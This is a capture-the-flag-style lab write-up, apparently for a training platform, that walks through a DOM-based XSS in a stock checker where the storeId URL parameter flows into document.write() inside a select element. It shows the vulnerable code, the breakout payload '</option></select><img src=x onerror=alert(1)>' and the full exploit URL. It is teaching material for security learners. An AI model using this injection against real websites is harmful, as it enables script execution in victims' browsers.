## Lab Information

- **Type:** DOM-based Cross-Site Scripting (DOM XSS)
    
- **Functionality:** Stock checker
    
- **Source:** `location.search`
    
- **Parameter:** `storeId`
    
- **Sink:** `document.write()`
    
- **Context:** HTML inside `<select>` / `<option>`
    
- **Goal:** Break out of the `<select>` element and execute `alert(1)`
    

---

## 1. Lab Description

The stock checker functionality contains a **DOM-based XSS vulnerability**.

The application reads the `storeId` parameter from the URL using `URLSearchParams`, then writes the value into the page using `document.write()`.

The vulnerable code is:

```javascript
var stores = ["London","Paris","Milan"];

var store = (new URLSearchParams(window.location.search))
    .get('storeId');

document.write('<select name="storeId">');

if(store) {
    document.write('<option selected>'+store+'</option>');
}

for(var i=0;i<stores.length;i++) {
    if(stores[i] === store) {
        continue;
    }

    document.write('<option>'+stores[i]+'</option>');
}

document.write('</select>');
```

---

## 2. Identify the Source

The source is:

```javascript
window.location.search
```

The application extracts:

```javascript
(new URLSearchParams(window.location.search)).get('storeId')
```

Therefore, we control the value through:

```text
/product?productId=1&storeId=YOUR_INPUT
```

For example:

```text
/product?productId=1&storeId=London
```

---

## 3. Identify the Sink

The dangerous sink is:

```javascript
document.write()
```

The user-controlled value is inserted here:

```javascript
document.write('<option selected>'+store+'</option>');
```

So our input becomes part of the HTML written to the page.

---

## 4. Identify the Context

The application generates:

```html
<select name="storeId">
    <option selected>USER_INPUT</option>
</select>
```

Therefore, the input is inside:

```text
<select>
    <option>
        USER_INPUT
    </option>
</select>
```

The goal is to **escape this HTML context**.

---

## 5. Source → Sink

The complete data flow is:

```text
URL
 ↓
location.search
 ↓
URLSearchParams
 ↓
storeId
 ↓
document.write()
 ↓
<option>USER_INPUT</option>
 ↓
<select>
 ↓
HTML injection
 ↓
JavaScript execution
```

---

## 6. Finding the Payload

The lab specifically says:

> Break out of the select element and call the `alert` function.

So the payload needs to do two things:

### Step 1 — Close the HTML context

Close the surrounding `select` element:

```html
</select>
```

### Step 2 — Inject an executable element

Use an image with an error handler:

```html
<img src=x onerror=alert(1)>
```

Combine them:

```html
</select><img src=x onerror=alert(1)>
```

Because the value is originally inside an `<option>`, closing `</option>` first can make the payload more explicit:

```html
</option></select><img src=x onerror=alert(1)>
```

---

## 7. Final Payload

The successful payload was:

```html
</option></select><img src=x onerror=alert(1)>
```

Injected into:

```text
storeId
```

Final URL:

```text
/product?productId=1&storeId=</option></select><img src=x onerror=alert(1)>
```

The lab was solved successfully with this payload.

---

## 8. What Happens in the DOM

The application originally intends to generate:

```html
<select name="storeId">
    <option selected>London</option>
</select>
```

After injecting our payload, conceptually the browser receives:

```html
<select name="storeId">
    <option selected>
        </option>
        </select>

        <img src=x onerror=alert(1)>
```

The important part is that:

```html
</select>
```

escapes the `<select>` context.

Then:

```html
<img src=x onerror=alert(1)>
```

creates an element capable of executing JavaScript.

Because `x` is not a valid image resource, the `error` event fires:

```javascript
alert(1)
```

---

## 9. Why This Is DOM XSS

The vulnerability is processed by client-side JavaScript:

```text
location.search
        ↓
JavaScript
        ↓
document.write()
        ↓
DOM
        ↓
JavaScript execution
```

The server does not need to reflect the payload.

Therefore, this is:

**DOM-based Cross-Site Scripting (DOM XSS)**

---

## 10. Important Testing Methodology

When you see:

```javascript
document.write(...)
```

immediately investigate whether attacker-controlled data reaches it.

Look for sources such as:

```javascript
location.search
location.hash
location.href
document.URL
document.referrer
```

Then identify the exact HTML context.

For this lab:

```text
Source:
location.search

Parameter:
storeId

Sink:
document.write()

Context:
<select>
    <option>
        USER_INPUT
    </option>
</select>
```

---

## 11. Key Lesson

The important thing is not memorizing:

```html
</option></select><img src=x onerror=alert(1)>
```

Instead, understand the methodology:

```text
1. Find the source
       ↓
location.search

2. Find the parameter
       ↓
storeId

3. Find the sink
       ↓
document.write()

4. Determine the context
       ↓
<option>USER_INPUT</option>

5. Break out of the context
       ↓
</option></select>

6. Inject executable HTML
       ↓
<img src=x onerror=alert(1)>
```

---

## 12. Lab Checklist

-  Identify DOM XSS
    
-  Identify `location.search`
    
-  Identify `storeId`
    
-  Identify `URLSearchParams`
    
-  Identify `document.write()`
    
-  Identify `<select>` context
    
-  Identify `<option>` context
    
-  Break out of `<option>`
    
-  Break out of `<select>`
    
-  Inject `<img>`
    
-  Trigger `onerror`
    
-  Execute `alert(1)`
    
-  Solve the lab
    

---

## 13. Final Attack Flow

```text
/product?productId=1&storeId=PAYLOAD
                    ↓
            location.search
                    ↓
          URLSearchParams
                    ↓
              storeId
                    ↓
           document.write()
                    ↓
       <option>PAYLOAD</option>
                    ↓
          Break HTML context
                    ↓
       </select><img ...>
                    ↓
             onerror
                    ↓
             alert(1)
```

## Final Takeaway

> When `location.search` reaches `document.write()`, don't just test whether your input is reflected. First identify **where the input is inserted in the HTML**, then determine what tags need to be closed to escape that context.

**Source → Sink → Context → Breakout → Execution**